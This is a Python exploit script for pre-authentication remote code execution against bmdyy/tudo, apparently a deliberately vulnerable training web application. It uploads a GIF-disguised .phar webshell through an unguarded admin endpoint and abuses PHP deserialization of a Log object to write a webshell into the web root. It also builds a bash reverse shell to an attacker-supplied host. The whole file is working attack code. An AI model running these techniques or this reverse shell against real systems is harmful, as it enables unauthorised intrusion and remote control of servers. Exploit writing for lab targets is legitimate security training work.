#!/usr/bin/env python3
# Pre-auth RCE on bmdyy/tudo (not just admin)
# xpnt0
# December 2026
#
# The missing isadmin guard on the /admin/ endpoints does not only yield the
# admin account (see importUser / the README). It gives direct, pre-auth RCE
# through two separate endpoints, with NO session cookie:
#
#   phar        -> POST /admin/upload_image.php a GIF-magic .phar, then GET it
#                  from /images/. upload_image.php has no session check.
#   deserialize -> POST a serialized Log object to /admin/import_user.php.
#                  Log::__destruct writes attacker-controlled content to an
#                  attacker-controlled path; drop a .php into the web root.
#
# Both the payload-building steps (the .phar bytes and the PHP serialized Log
# object) are done in pure Python, no php/node binary needed.

import argparse
import re
import secrets

import requests

# A tiny valid GIF header so getimagesize() on upload_image.php accepts the file,
# followed by the PHP payload. Served from /images/ as .phar, PHP runs it.
GIF_HEADER = b"GIF89a\x01\x00\x01\x00\x00\x00\x00"
WEBSHELL = b'<?php echo "<out>".shell_exec($_GET["cmd"])."</out>"; ?>'


def extract(text):
    # Pull the command output back out of the <out>...</out> markers.
    m = re.search(r"<out>(.*?)</out>", text, re.DOTALL)
    return m.group(1).strip() if m else None


def serialize_log(path, content):
    # PHP serialize() of a TUDO Log object (byte-length strings). Log::__destruct
    # does file_put_contents($this->f, $this->m, FILE_APPEND).
    def s(v):
        b = v.encode()
        return 's:{}:"{}";'.format(len(b), v)
    body = s("f") + s(path) + s("m") + s(content)
    return 'O:3:"Log":2:{{{}}}'.format(body)


def rce_phar(target, cmd):
    # Route 1: unauthenticated upload + execute. No cookie is sent.
    name = secrets.token_hex(6) + ".phar"
    payload = GIF_HEADER + WEBSHELL
    s = requests.Session()
    files = {"image": (name, payload, "image/gif")}
    r = s.post(target + "/admin/upload_image.php", data={"title": "poc"},
               files=files, allow_redirects=False)
    if r.status_code not in (200, 302):
        print("[-] phar: upload_image.php returned {}".format(r.status_code))
        return None
    print("[*] phar: uploaded {} (no cookie sent)".format(name))
    # Side effect: a row is added to motd_images (path, title).
    r = s.get("{}/images/{}".format(target, name), params={"cmd": cmd})
    out = extract(r.text)
    if out:
        print("[+] phar: RCE confirmed -> {}".format(out))
    else:
        print("[-] phar: no command output (HTTP {})".format(r.status_code))
    return out


def rce_deserialize(target, cmd, webroot):
    # Route 2: unauthenticated PHP object injection -> Log::__destruct file write.
    name = secrets.token_hex(6) + ".php"
    path = webroot.rstrip("/") + "/" + name
    content = '<?php echo "<out>".shell_exec($_GET["cmd"])."</out>"; ?>'
    payload = serialize_log(path, content)
    s = requests.Session()
    # The INSERT inside import_user.php fails (Log has no username property, so
    # PHP emits an "Undefined property" warning), but __destruct still fires and
    # writes the file. No cookie is sent.
    r = s.post(target + "/admin/import_user.php", data={"userobj": payload},
               allow_redirects=False)
    if r.status_code not in (200, 302):
        print("[-] deserialize: import_user.php returned {}".format(r.status_code))
        return None
    print("[*] deserialize: wrote {} via Log::__destruct (no cookie sent)".format(name))
    r = s.get("{}/{}".format(target, name), params={"cmd": cmd})
    out = extract(r.text)
    if out:
        print("[+] deserialize: RCE confirmed -> {}".format(out))
    else:
        print("[-] deserialize: no command output (HTTP {})".format(r.status_code))
    return out


def main():
    parser = argparse.ArgumentParser(
        description="Pre-auth RCE on bmdyy/tudo via the unguarded /admin/ endpoints")
    parser.add_argument("target", help="Target URL, e.g. http://localhost:8000")
    parser.add_argument("--route", choices=["phar", "deserialize", "both"],
                        default="both", help="Which route to run (default: both)")
    parser.add_argument("--webroot", default="/var/www/html",
                        help="Server web root for the deserialize route")
    parser.add_argument("--shell", metavar="LHOST:LPORT",
                        help="Run a bash reverse shell instead of 'id'")
    args = parser.parse_args()

    target = args.target.rstrip("/")
    if args.shell:
        lhost, lport = args.shell.rsplit(":", 1)
        cmd = "bash -c 'bash -i >& /dev/tcp/{}/{} 0>&1'".format(lhost, lport)
    else:
        cmd = "id"

    if args.route in ("phar", "both"):
        rce_phar(target, cmd)
    if args.route in ("deserialize", "both"):
        rce_deserialize(target, cmd, args.webroot)


if __name__ == "__main__":
    main()
